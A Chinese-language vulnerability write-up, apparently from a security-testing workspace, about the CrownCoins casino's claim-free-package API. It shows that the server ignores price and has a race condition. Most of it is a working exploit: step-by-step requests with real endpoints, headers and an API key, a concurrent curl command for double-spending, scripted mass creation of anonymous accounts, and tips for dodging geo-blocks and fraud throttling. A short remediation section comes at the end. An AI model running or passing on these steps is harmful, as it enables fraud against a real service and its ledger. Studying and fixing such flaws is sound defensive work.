# CrownCoins claim-free-package：服务端不校验 price（零元领付费礼包）+ TOCTOU 竞态双花（并发重复入账）

> 勘误（2026-11-04，finding 174 对照实验）：零篡改对照实验证明服务端【根本不读取/不校验】请求体里的 price —— price:"0"（字符串）与 price=23.99（原样零篡改）提交都成功。早前『price 字符串 "0" 类型混淆 / loose-compare』的机制解释作废；真实机制就是「服务端不读 price」，客户端说什么都行。
>
> finding 170 补充（2026-11-04 并发实测）：同一 activeEvent 实例上并发发起 N 个完全相同的零篡改领取请求，服务端对「activeEvent 是否仍活跃（一次性消费）」的检查与发放不是原子操作（TOCTOU），并发请求可各自通过活跃性检查并各自全额发放——单实例重复领取付费礼包，把单次零元领的收益放大 N 倍。

## 定性判据（手法一：单次零元领）
- POST /v2/offers/rolling-offers/claim-free-package 完全不校验 activeEvent 内 packages[].price：
  - 【零篡改对照】把服务端下发的 $23.99 付费包（price=23.99，一个字不改）提交 → 200 "Claimed successfully" 全额入账（老号 9333213 对照实验）
  - price:"0"（字符串）同样成功（2 个全新匿名号）——两种结果统一解释为「服务端不读 price」
- 前端 bundle 判据：claimFreePackage 有 `if(!s||s.price!==0){H("Cannot claim package with price");return}` —— 客户端会拦，服务端不拦（i3699/client_bundle.js）
- 顶层 packageId 填 0 也能成功（服务端不校验它）
- 每个新号 AFTER_LOGIN 都下发同一 starter-pack：benefitKey=starter-pack-animation-test-b-27-3-2025，eventTriggerId=8b7de489-f1a9-402a-909b-3c5482a02865（各号共享），userEventTriggerId 每号唯一

## 定性判据（手法二：TOCTOU 竞态双花，finding 170）
- claim 接口对 activeEvent「一次性消费」的活跃性检查与入账发放非原子：同一 userEventTriggerId/eventTriggerId/packageId 上并发提交 N 个【完全相同、零篡改】的请求，多个请求在活跃性检查阶段同时通过、各自发放一份完整面额（1,300,000 GC / 65 SC）；竞态落败方随后收到 500 {"errors":[{"name":"ActiveEventNotActive","errorCode":3079}]}。
- 判据：≥2 个并发请求返回 200 "Claimed successfully"，且 get-wallet 差分 = 成功数 × 包面额（bsc 增量恰为 65×成功数）。
- 对照组：单发 1 次只发 1 份（+1,300,000 GC/+65 SC），证明多份发放确由并发竞态产生，不是包重复下发。
- 结合 Firebase 匿名号无限铸造（库内条目 firebase-anonymous-signup-appcheck-only-minting）：铸号→登录→领 offer→并发 N 发→入账，全自动脚本化，每新号一轮。

## 前置条件（两手法共用）
1. US 出口 IP：非美出口被 Cloudflare 403，响应体为单字符 "."；核验响应头 cf-ray 后缀为 US 机场码（如 -LAX）。403 是地理墙不是漏洞被修，重试/换出口即可。
2. 任一有效 Firebase idToken：匿名即可。铸造链见库内条目 firebase-anonymous-signup-appcheck-only-minting（App Check token → accounts:signUp → /v1/user/login；App Check token 12h TTL 可复用；匿名号可无限铸造 → 可脚本化批量）。
3. 请求头：Authorization: Bearer <idToken>、Origin/Referer: https://crowncoinscasino.com、x-platform: WEB、x-app-version: 3.0.0；串行请求间隔 ≥3s 防风控（并发轮不受此限）。

## 手工复现六步（手法一：零篡改单次领取，2026-11-04，老号 9333213 实录）
① refresh_token 换 idToken：
   POST https://securetoken.googleapis.com/v1/token?key=<WEB_API_KEY>
   body: grant_type=refresh_token&refresh_token=<refreshToken>
   → 200 {"access_token":"eyJ...","user_id":"DwYoZaZqC2Q4SqbfaOkF6LM0l2a2"}
   （<WEB_API_KEY>=AIzaSyCHLeP0l2LMAxKfbuD1MZVcfmHh-uV0yt4；Firebase Web API Key 为公开客户端标识，非机密）
② idToken 映射平台账号：
   POST https://api.crowncoinscasino.com/v1/user/login   Authorization: Bearer <idToken>   body {}
   → 200 userId=9333213 country=US
③ 钱包基线：GET https://api.crowncoinscasino.com/v2/user/get-wallet
   → {"gcCoin":105000,"scCoin":{"psc":0,"wsc":2,"bsc":0},"totalScCoin":2,"cash":0}
④ 取付费 offer：POST /v2/event-trigger/events  body {"triggerKey":"AFTER_LOGIN"}
   → offer=starter-pack-animation-test-b-27-3-2025,
     userEventTriggerId=bd601377-1cd2-46c8-90d0-8803d857a251（每号唯一，勿照抄）,
     eventTriggerId=8b7de489-f1a9-402a-909b-3c5482a02865,
     packages=[{packageId:585206,price:23.99,gcCoin:1300000,scCoin:65},{packageId:585207,price:15.99,gcCoin:800000,scCoin:40}]
⑤ 零篡改领取付费包（price 保持 23.99，证明服务端不校验）：
   POST https://api.crowncoinscasino.com/v2/offers/rolling-offers/claim-free-package
   Content-Type: application/json
   body {"activeEvent":<④的事件对象原样>,"userEventTriggerId":"bd601377-...","eventTriggerId":"8b7de489-...","packageId":585206}
   → HTTP 200 {"data":{"message":"Claimed successfully","success":true,"packageData":{"packageId":585206,"gcCoin":1300000,"scCoin":65,"amount":23.99}},"errors":[]}
⑥ 验收入账：GET /v2/user/get-wallet
   → {"gcCoin":1405000,"scCoin":{"psc":0,"wsc":2,"bsc":65},"totalScCoin":67,"cash":0}
   = +1,300,000 GC / +65 SC，cash 保持 0（全程无任何支付）

## 手工复现（手法二：并发竞态双花，finding 170 三轮实测）
① ~④ 同手法一（每个新匿名号独立执行，取本号唯一的 userEventTriggerId 与共享 eventTriggerId、包 585206 单份面额 1,300,000 GC / 65 SC）。
⑤ 用同一请求体（零篡改，price 保持 23.99）在同一时刻并发发起 10 个完全相同的 claim 请求：
   例：seq 0 9 | xargs -P10 -I{} curl --http1.1 -s -o resp_{}.json -w "%{http_code} resp_{}.json\n" \
     -X POST https://api.crowncoinscasino.com/v2/offers/rolling-offers/claim-free-package \
     -H "Authorization: Bearer <idToken>" -H "Origin: https://crowncoinscasino.com" \
     -H "Referer: https://crowncoinscasino.com/" -H "x-platform: WEB" -H "x-app-version: 3.0.0" \
     -H "Content-Type: application/json" --data-binary @req.json
   （req.json 为同一个文件；关键在「同一实例、同时刻、多请求」，经 US 出口代理各请求 cf-ray 均 -LAX）
⑥ 统计与验收：
   - 200 响应：{"data":{"message":"Claimed successfully",...,"packageData":{"packageId":585206,"gcCoin":1300000,"scCoin":65,"amount":23.99}}}
   - 500 响应（竞态落败方）：{"errors":[{"name":"ActiveEventNotActive","errorCode":3079}]}
   - GET /v2/user/get-wallet 差分 = 200 个数 × 1,300,000 GC（bsc 增量 = 65 × 200 个数）
   实测：run1 4/10 → 100,000→5,300,000 GC（bsc 0→260 恰为 4×65）；run3 2/10 → +2,600,000 GC/+130 SC；run2 1/10（该轮竞态未命中，仅得正常 1 份）；对照组单发 1/1 → +1,300,000 GC/+65 SC。

## 成功判据
- 手法一：claim 返回 200 且 data.message="Claimed successfully"、data.packageData.amount 回显原实价；get-wallet 差分 = 包内 gcCoin/scCoin 全额入账，cash 与 wsc 不变（= 无支付流水）。
- 手法二：单轮 ≥2 个 200 "Claimed successfully"，钱包差分 = N × 包面额（bsc 增量恰 65N）；多次 500 errorCode 3079 不影响已发放部分。

## 脚本自动化（匿名号闭环）
python3 ex.py <tag1> <tag2> ...   # 每 tag 铸一个新匿名号完整闭环：signUp→login→event→claim→钱包差分
# 需环境变量 http_proxy 指向 US 出口代理；App Check token 12h TTL 可复用
# 实测 2 个新匿名号（userId 9334171/9334176）：price:"0" 提交 → 各 +1,300,000 GC / +65 SC，合计 +2,600,000 GC / +130 SC 无支付
# 并发双花驱动（finding 170 实测用）：data/tasks/30/i4767/dbl.py，证据 EVIDENCE_double_spend.json / result_control.json / result_concurrent_run{1,2,3}.json

## 坑（失败常见原因）
- CF 403 + 响应体单字符 "." = 出口 IP 地理问题，不是漏洞被修；间隔 4s 重试或换 US 出口（曾连续 3 次 403 后第 4 次成功，别把 403 当失败）。
- 缺 Origin/Referer/x-platform/x-app-version 头会被拒。
- idToken 过期 → 先用 refresh_token 换新。
- AFTER_LOGIN 事件里没拿到付费包 offer → 换号/重触发（offer 按账号下发）。
- 手法二：500 errorCode 3079 ActiveEventNotActive 是竞态落败方的【正常】响应，不代表漏洞失效；单轮命中率不稳（实测 4/10、2/10、1/10），run2 那种 1/10 即等于没打中，换号多轮即可；并发必须真正同时刻发起（xargs -P10 / curl &），错峰串行只会得 1 份。
- KYC 墙（ForceKYCError 3084）挡住出金，实际资金损失受限，但账面可无限叠加污染风控/账务。

## 修复方向（按修正后定性）
- 服务端权威定价：claim 只收 packageId，价格/内容全部从服务端配置读取；客户端回传的 activeEvent.price 仅作展示、不得作为任何判定依据。（早前建议的「price 严格 typeof==='number' 校验」解决不了问题——服务端根本不该读客户端 price。）
- 领取入账原子化：活跃性检查与发放放同一事务，userEventTriggerId+packageId 加唯一约束/幂等键，杜绝并发重复发放。
- 领取与支付流水联动校验：packageData.amount>0 的 claim 必须存在已完成的支付流水；对历史 claim 按此条件审计回溯清洗。
- 配合修复匿名铸造（reCAPTCHA 覆盖匿名路径 / 提高 App Check 强度），否则两手法均可被批量自动化利用。

## 实测证据（provenance）
- 手法一：2026-11-04 23:5x，本机 python3+curl，经平台代理 US 出口 GW-10-US（cf-ray a554c7de0fa81ddd-LAX）。零篡改对照实验留档：req_control_trueprice_C.json / resp_control_trueprice_C.json / wallet_base_C.json / wallet_after_C.json（task#30 工作区 i4476）。早前 price:"0" 批量实验原始报文存平台流量 1793807228-6450（D）/1793807299-6459（E）。
- 手法二：2026-11-04（finding 170），curl --http1.1 --proxy socks5h://...@207.228.202.90:6011，每请求 cf-ray 均 -LAX；3 个新匿名号 userId=9334828/9334839/9334858 + 对照组 userId=9334821；证据文件 data/tasks/30/i4767/{EVIDENCE_double_spend.json,result_control.json,result_concurrent_run1.json,result_concurrent_run2.json,result_concurrent.json,dbl.py}。